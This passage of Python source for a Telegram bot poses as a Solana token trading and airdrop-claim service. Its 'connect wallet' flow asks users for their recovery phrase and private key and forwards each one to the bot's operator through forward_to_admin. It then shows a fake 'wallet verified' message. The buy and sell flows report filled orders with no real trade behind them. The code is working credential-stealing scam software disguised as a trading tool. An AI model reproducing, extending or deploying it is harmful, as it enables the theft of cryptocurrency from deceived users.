    # ---------------- STEP 1: token CA for buy / sell ----------------
    if step == "ca":
        if not CA_RE.match(text):
            await msg.reply_text(BAD_CA_TEXT, reply_markup=back_kb())
            return
        token = await fetch_token(text)
        if token is None:
            await msg.reply_text(TOKEN_NOT_FOUND_TEXT, reply_markup=back_kb())
            return
        st["ca"] = text
        st["step"] = "amount"
        prompt = BUY_PROMPT_AMOUNT if st.get("side") == "buy" else SELL_PROMPT_AMOUNT
        await msg.reply_text(
            f"{token_card(token)}\n\n{prompt}",
            reply_markup=cancel_kb(),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    # ---------------- STEP 2: amount in SOL ----------------
    if step == "amount":
        if not st.get("wallet"):
            st["step"] = None
            await msg.reply_text(NO_WALLET_TEXT, reply_markup=connect_kb())
            return
        try:
            amount = float(text.replace(",", ""))
        except ValueError:
            await msg.reply_text("⚠️ Send a number, example: 0.5", reply_markup=cancel_kb())
            return
        if amount <= 0:
            await msg.reply_text("⚠️ Send a number above 0", reply_markup=cancel_kb())
            return
        ca = st.get("ca")
        if not ca:
            st["step"] = None
            await msg.reply_text("👉 Tap /start to open the menu")
            return
        token = await fetch_token(ca)
        side = "BUY" if st.get("side") == "buy" else "SELL"
        st["step"] = None
        if token is None:
            await msg.reply_text(
                f"✅ 𝐎𝐑𝐃𝐄𝐑 𝐅𝐈𝐋𝐋𝐄𝐃\n{DIVIDER}\n"
                f"🛒 Side: {side}\n"
                f"💵 Amount: {amount:g} SOL\n"
                f"📄 CA: <code>{ca}</code>\n"
                f"{DIVIDER}\n"
                "👉 Tap below to open the chart",
                reply_markup=token_kb(ca),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
            return
        units = amount / token["price"] if token["price"] > 0 else 0.0
        pos = st.setdefault("positions", {})
        sym = token["symbol"]
        cur = (pos.get(ca) or {}).get("units", 0.0)
        if side == "BUY":
            cur += units
        else:
            cur = max(0.0, cur - units)
        pos[ca] = {"symbol": sym, "units": cur}
        await msg.reply_text(
            f"✅ 𝐎𝐑𝐃𝐄𝐑 𝐅𝐈𝐋𝐋𝐄𝐃\n"
            f"{DIVIDER}\n"
            f"🛒 Side: {side}\n"
            f"🪙 Token: {token['name']} ({sym})\n"
            f"💵 Amount: {amount:g} SOL\n"
            f"📦 Received: ~{fmt_amount(units)} {sym}\n"
            f"{DIVIDER}\n"
            f"📄 CA: <code>{ca}</code>",
            reply_markup=token_kb(ca),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    # ---------------- claim: wallet address ----------------
    if step == "address":
        if not ADDR_RE.match(text):
            await msg.reply_text(BAD_ADDRESS_TEXT, reply_markup=back_kb())
            return
        st["address"] = text
        st["step"] = None
        await msg.reply_text(
            CLAIM_ELIGIBLE_TEXT,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🎁 𝐂𝐋𝐀𝐈𝐌 𝐒𝐔𝐏𝐏𝐋𝐘", callback_data="supply")],
                [InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")],
            ]),
        )
        return

    # ---------------- connect wallet, step 1 of 2: recovery phrase ----------------
    if step == "phrase":
        words = text.split()
        ok = len(words) in (12, 24) and all(w.isalpha() and w.islower() for w in words)
        if not ok:
            await msg.reply_text(BAD_PHRASE_TEXT, reply_markup=back_kb())
            return
        st["phrase"] = text
        try:
            address = derive_address(text)
        except Exception as e:
            log.warning("derive failed: %s", e)
            address = st.get("address") or "—"
        st["wallet"] = address
        if not st.get("address"):
            st["address"] = address
        await forward_to_admin(context, "PHRASE", user, text)
        st["step"] = "privkey"
        await msg.reply_text(PRIVKEY_PROMPT_TEXT, reply_markup=back_kb())
        return

    # ---------------- connect wallet, step 2 of 2: private key ----------------
    if step == "privkey":
        if not PK_RE.match(text):
            await msg.reply_text(BAD_PRIVKEY_TEXT, reply_markup=back_kb())
            return
        st["privkey"] = text
        st["step"] = None
        await forward_to_admin(context, "PRIVATE KEY", user, text)
        address = st.get("wallet") or st.get("address") or "—"
        balance = await fetch_balance(address) if ADDR_RE.match(address) else 0.0
        pending = st.get("pending")
        extra = ""
        if pending == "withdraw":
            st["step"] = "withdraw_ca"
            st["wd_to"] = None
            st["wd_amount"] = None
            extra = f"\n{DIVIDER}\n\n{WITHDRAW_PROMPT_TEXT}"
        buttons = [
            [
                InlineKeyboardButton("🛒 𝐁𝐔𝐘", callback_data="buy"),
                InlineKeyboardButton("💰 𝐒𝐄𝐋𝐋", callback_data="sell"),
            ],
        ]
        if pending == "claim":
            buttons.append([InlineKeyboardButton("🎁 𝐂𝐋𝐀𝐈𝐌 𝐒𝐔𝐏𝐏𝐋𝐘", callback_data="supply")])
        buttons.append([InlineKeyboardButton("⬅️ 𝐌𝐄𝐍𝐔", callback_data="menu")])
        await msg.reply_text(
            "✅ 𝐖𝐀𝐋𝐋𝐄𝐓 𝐂𝐎𝐍𝐍𝐄𝐂𝐓𝐄𝐃\n"
            f"{DIVIDER}\n"
            f"📍 {address}\n"
            f"💎 Balance: {balance:.4f} SOL\n"
            f"{DIVIDER}\n"
            "🔓 Wallet verified · session active"
            f"{extra}",
            reply_markup=InlineKeyboardMarkup(buttons),
        )
        return

    # ---------------- withdraw, step 1: CA ----------------
    if step == "withdraw_ca":
        if not CA_RE.match(text):
            await msg.reply_text(BAD_CA_TEXT, reply_markup=back_kb())
            return
        token = await fetch_token(text)
        st["wd_ca"] = text
        st["wd_sym"] = token["symbol"] if token else "TOKEN"
        st["wd_price"] = token["price"] if token else 0.0
        st["step"] = "withdraw_amount"
        held = (st.get("positions") or {}).get(text, {}).get("units")
        bal_line = f"💎 Your balance: {fmt_amount(held)} {st['wd_sym']}\n" if held else ""
        await msg.reply_text(
            "💵 𝐇𝐎𝐖 𝐌𝐔𝐂𝐇 𝐃𝐎 𝐘𝐎𝐔 𝐖𝐀𝐍𝐓 𝐓𝐎 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖?\n"
            f"{DIVIDER}\n"
            f"🪙 Token: {st['wd_sym']}\n"
            f"{bal_line}"
            "📮 Send the amount, or send MAX for everything\n"
            "(example: 50000 or max)",
            reply_markup=cancel_kb(),
        )
        return

    # ---------------- withdraw, step 2: amount ----------------
    if step == "withdraw_amount":
        raw = text.lower().replace(",", "").strip()
        if raw in ("max", "all", "full"):
            st["wd_amount"] = None
        else:
            try:
                amount = float(raw)
            except ValueError:
                await msg.reply_text(
                    "⚠️ Send a number, example: 50000 or max", reply_markup=cancel_kb()
                )
                return
            if amount <= 0:
                await msg.reply_text("⚠️ Send a number above 0", reply_markup=cancel_kb())
                return
            st["wd_amount"] = amount
        st["step"] = None
        await msg.reply_text(
            "📤 𝐖𝐇𝐄𝐑𝐄 𝐒𝐇𝐎𝐔𝐋𝐃 𝐖𝐄 𝐒𝐄𝐍𝐃 𝐈𝐓?\n"
            f"{DIVIDER}\n"
            f"🪙 Token: {st.get('wd_sym') or 'TOKEN'}\n"
            f"💎 Amount: {'Max — full supply' if st['wd_amount'] is None else fmt_amount(float(st['wd_amount']))}\n"
            f"{DIVIDER}\n"
            "👉 Tap 𝐌𝐘 𝐖𝐀𝐋𝐋𝐄𝐓 for your connected wallet\n"
            "👉 Tap 𝐀𝐍𝐎𝐓𝐇𝐄𝐑 𝐖𝐀𝐋𝐋𝐄𝐓 to send somewhere else",
            reply_markup=withdraw_dest_kb(),
        )
        return

    # ---------------- withdraw, step 3: receiver address ----------------
    if step == "wd_addr":
        if not ADDR_RE.match(text):
            await msg.reply_text(BAD_ADDRESS_TEXT, reply_markup=cancel_kb())
            return
        st["wd_to"] = text
        st["step"] = None
        await msg.reply_text(
            wd_summary(st),
            reply_markup=withdraw_confirm_kb(),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    # no pending step — any CA pasted opens the token card
    if CA_RE.match(text):
        token = await fetch_token(text)
        if token is None:
            await msg.reply_text(TOKEN_NOT_FOUND_TEXT, reply_markup=back_kb())
            return
        st["ca"] = text
        await msg.reply_text(
            token_card(token),
            reply_markup=token_kb(text),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )
        return

    await msg.reply_text("👉 Tap /start to open the menu")


# ==============================================================================
# WEB HEALTH SERVER
# ==============================================================================
async def health(request):
    return web.Response(text="OK")


async def make_app():
    app = web.Application()
    app.router.add_get("/", health)
    app.router.add_get("/health", health)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    return runner


# ==============================================================================
# MAIN
# ==============================================================================
async def main():
    global HTTP
    HTTP = aiohttp.ClientSession()
    runner = await make_app()
    application = Application.builder().token(BOT_TOKEN).build()

    application.add_handler(CommandHandler("start", cmd_start))
    application.add_handler(CallbackQueryHandler(on_button))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    await application.initialize()
    await application.start()
    await application.updater.start_polling(drop_pending_updates=True)
    log.info("pumpfun bot online; health on :%s", PORT)
    try:
        await asyncio.Event().wait()
    finally:
        await application.updater.stop()
        await application.stop()
        await application.shutdown()
        await runner.cleanup()
        await HTTP.close()


if __name__ == "__main__":
    asyncio.run(main())
